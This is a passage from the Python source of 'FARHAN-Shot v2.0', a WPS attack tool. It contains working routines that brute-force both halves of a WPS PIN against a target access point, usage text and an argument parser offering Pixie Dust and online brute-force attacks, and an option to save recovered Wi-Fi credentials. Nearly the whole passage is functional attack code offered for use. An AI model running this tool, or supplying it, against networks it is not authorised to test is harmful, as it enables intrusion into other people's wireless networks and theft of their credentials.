                print(f'{err} WPS transaction failed, retrying...')
                return self.__first_half_bruteforce(bssid, f_half, delay)
            
            f_half = str(int(f_half) + 1).zfill(4)
            self.bruteforce.registerAttempt(f_half)
            
            if delay:
                time.sleep(delay)
        
        print(f'{err} First half not found')
        return None
    
    def __second_half_bruteforce(self, bssid: str, f_half: str, s_half: str, delay: float = None) -> Optional[str]:
        """Bruteforce second half of WPS PIN."""
        checksum = self.generator.checksum
        
        while int(s_half) < 1000:
            t = int(f_half + s_half)
            pin = f'{f_half}{s_half}{checksum(t)}'
            self.single_connection(bssid, pin)
            
            if self.connection_status.last_m_message > 6:
                return pin
            elif self.connection_status.status == 'WPS_FAIL':
                print(f'{err} WPS transaction failed, retrying...')
                return self.__second_half_bruteforce(bssid, f_half, s_half, delay)
            
            s_half = str(int(s_half) + 1).zfill(3)
            self.bruteforce.registerAttempt(f_half + s_half)
            
            if delay:
                time.sleep(delay)
        
        return None
    
    def cleanup(self):
        """Clean up resources."""
        try:
            if hasattr(self, 'retsock') and self.retsock:
                self.retsock.close()
            if hasattr(self, 'wpas') and self.wpas:
                self.wpas.terminate()
            if os.path.exists(self.res_socket_file):
                os.remove(self.res_socket_file)
            if os.path.exists(self.tempdir):
                shutil.rmtree(self.tempdir, ignore_errors=True)
            if os.path.exists(self.tempconf):
                os.remove(self.tempconf)
        except Exception as e:
            print(f"Cleanup error: {e}")


# 
# GLOBAL FUNCTIONS
# 

def ifaceUp(iface: str, down: bool = False) -> bool:
    """Bring network interface up or down."""
    action = 'down' if down else 'up'
    cmd = f'ip link set {iface} {action}'
    result = subprocess.run(cmd, shell=True, stdout=sys.stdout, stderr=sys.stdout)
    return result.returncode == 0


def die(msg: str):
    """Print error and exit."""
    sys.stderr.write(msg + '\n')
    sys.exit(1)


def usage() -> str:
    """Display usage information."""
    return """
FARHAN-Shot v2.0 - WPS Penetration Testing Tool

Usage: FARHAN-Shot [options]

Required Arguments:
    -i, --interface=<wlan0>    : Wireless interface name

Optional Arguments:
    -b, --bssid=<MAC>          : Target BSSID
    -p, --pin=<WPS PIN>        : Use specific PIN (4 or 8 digits)
    -K, --pixie-dust           : Run Pixie Dust attack
    -B, --bruteforce           : Run online bruteforce attack
    --pbc                      : WPS Push Button Configuration

Advanced Arguments:
    -d, --delay=<N>            : Delay between attempts (seconds)
    -w, --write               : Save credentials on success
    -F, --pixie-force         : Force pixiewps with extended range
    -X, --show-pixie-cmd      : Show pixiewps command
    --vuln-list=<file>        : Vulnerable device list (default: vulnwsc.txt)
    --iface-down              : Down interface when done
    -l, --loop                : Run in loop mode
    -r, --reverse-scan        : Reverse network scan order
    --mtk-wifi               : Use MediaTek Wi-Fi driver
    -v, --verbose            : Verbose output

Examples:
    FARHAN-Shot -i wlan0 -b 00:11:22:33:44:55 -K
    FARHAN-Shot -i wlan0 -b 00:11:22:33:44:55 -p 12345670
    FARHAN-Shot -i wlan0 --pixie-dust --pixie-force
"""


# 
# MAIN ENTRY POINT
# 

if __name__ == '__main__':
    _verify_banner_integrity()
    
    import argparse
    
    parser = argparse.ArgumentParser(
        description='FARHAN-Shot v2.0 - WPS Penetration Testing Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=usage()
    )
    
    parser.add_argument('-i', '--interface', type=str, required=True, help='Wireless interface')
    parser.add_argument('-b', '--bssid', type=str, help='Target BSSID')
    parser.add_argument('-p', '--pin', type=str, help='WPS PIN')
    parser.add_argument('-K', '--pixie-dust', action='store_true', help='Pixie Dust attack')
    parser.add_argument('-F', '--pixie-force', action='store_true', help='Force pixiewps extended range')
    parser.add_argument('-X', '--show-pixie-cmd', action='store_true', help='Show pixiewps command')
    parser.add_argument('-B', '--bruteforce', action='store_true', help='Online bruteforce')
    parser.add_argument('--pbc', action='store_true', help='WPS Push Button')
    parser.add_argument('-d', '--delay', type=float, help='Delay between attempts')
    parser.add_argument('-w', '--write', action='store_true', help='Save credentials')
    parser.add_argument('--iface-down', action='store_true', help='Down interface on exit')
    parser.add_argument('--vuln-list', type=str,
                        default=os.path.dirname(os.path.realpath(__file__)) + '/vulnwsc.txt',
                        help='Vulnerable device list')
    parser.add_argument('-l', '--loop', action='store_true', help='Loop mode')
    parser.add_argument('-r', '--reverse-scan', action='store_true', help='Reverse scan order')
    parser.add_argument('--mtk-wifi', action='store_true', help='MediaTek Wi-Fi driver')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    
    args = parser.parse_args()
    
    # Version check
    if sys.hexversion < 0x030600F0:
        die("Requires Python 3.6 or higher")
    
    # Root check
    if os.getuid() != 0:
        die("Must run as root")
    
    # MediaTek Wi-Fi setup
    if args.mtk_wifi:
        wmtWifi = Path("/dev/wmtWifi")
        if not wmtWifi.is_char_device():
            die("MediaTek Wi-Fi device not found")
        wmtWifi.chmod(0o644)
        wmtWifi.write_text("1")
    
    # Interface setup
    if not ifaceUp(args.interface):
        die(f'Cannot bring up interface {args.interface}')
    
    # Main loop
    while True:
        try:
            android_network = None
            
            if isAndroid():
                android_network = AndroidNetwork()
                android_network.storeAlwaysScanState()
                android_network.disableWifi()
            
            companion = Companion(args.interface, args.write, print_debug=args.verbose)
            
            if args.pbc:
                companion.single_connection(pbc_mode=True)
            else:
                # Get target if not specified
                if not args.bssid:
                    try:
                        with open(args.vuln_list, 'r', encoding='utf-8') as file:
                            vuln_list = file.read().splitlines()
                    except FileNotFoundError:
                        vuln_list = []
                    
                    scanner = WiFiScanner(args.interface, vuln_list)
                    if not args.loop:
                        print(f'{info} No BSSID specified - scanning for networks')
                    network_info = scanner.prompt_network()
                    
                    if network_info:
                        args.bssid = network_info[0]
                        args.ssid = network_info[1] if len(network_info) > 1 else None
                
                if args.bssid:
                    if args.bruteforce:
                        companion.smart_bruteforce(args.bssid, args.pin, args.delay)
                    else:
                        companion.single_connection(
                            bssid=args.bssid,
                            ssid=getattr(args, 'ssid', None),
                            pin=args.pin,
                            pixiemode=args.pixie_dust,
                            showpixiecmd=args.show_pixie_cmd,
                            pixieforce=args.pixie_force
                        )
            
            if not args.loop:
                break
            args.bssid = None
        
        except KeyboardInterrupt:
            if args.loop:
                if input(f"\n{ask} Exit script? [N/y]: ").lower() == 'y':
                    print(f"{info} Aborting...")
                    break
                args.bssid = None
            else:
                print(f"\n{info} Aborting...")
                break
        
        finally:
            if android_network:
                android_network.enableWifi()
    
    # Cleanup
    if args.iface_down:
        ifaceUp(args.interface, down=True)
    
    if args.mtk_wifi:
        Path("/dev/wmtWifi").write_text("0")
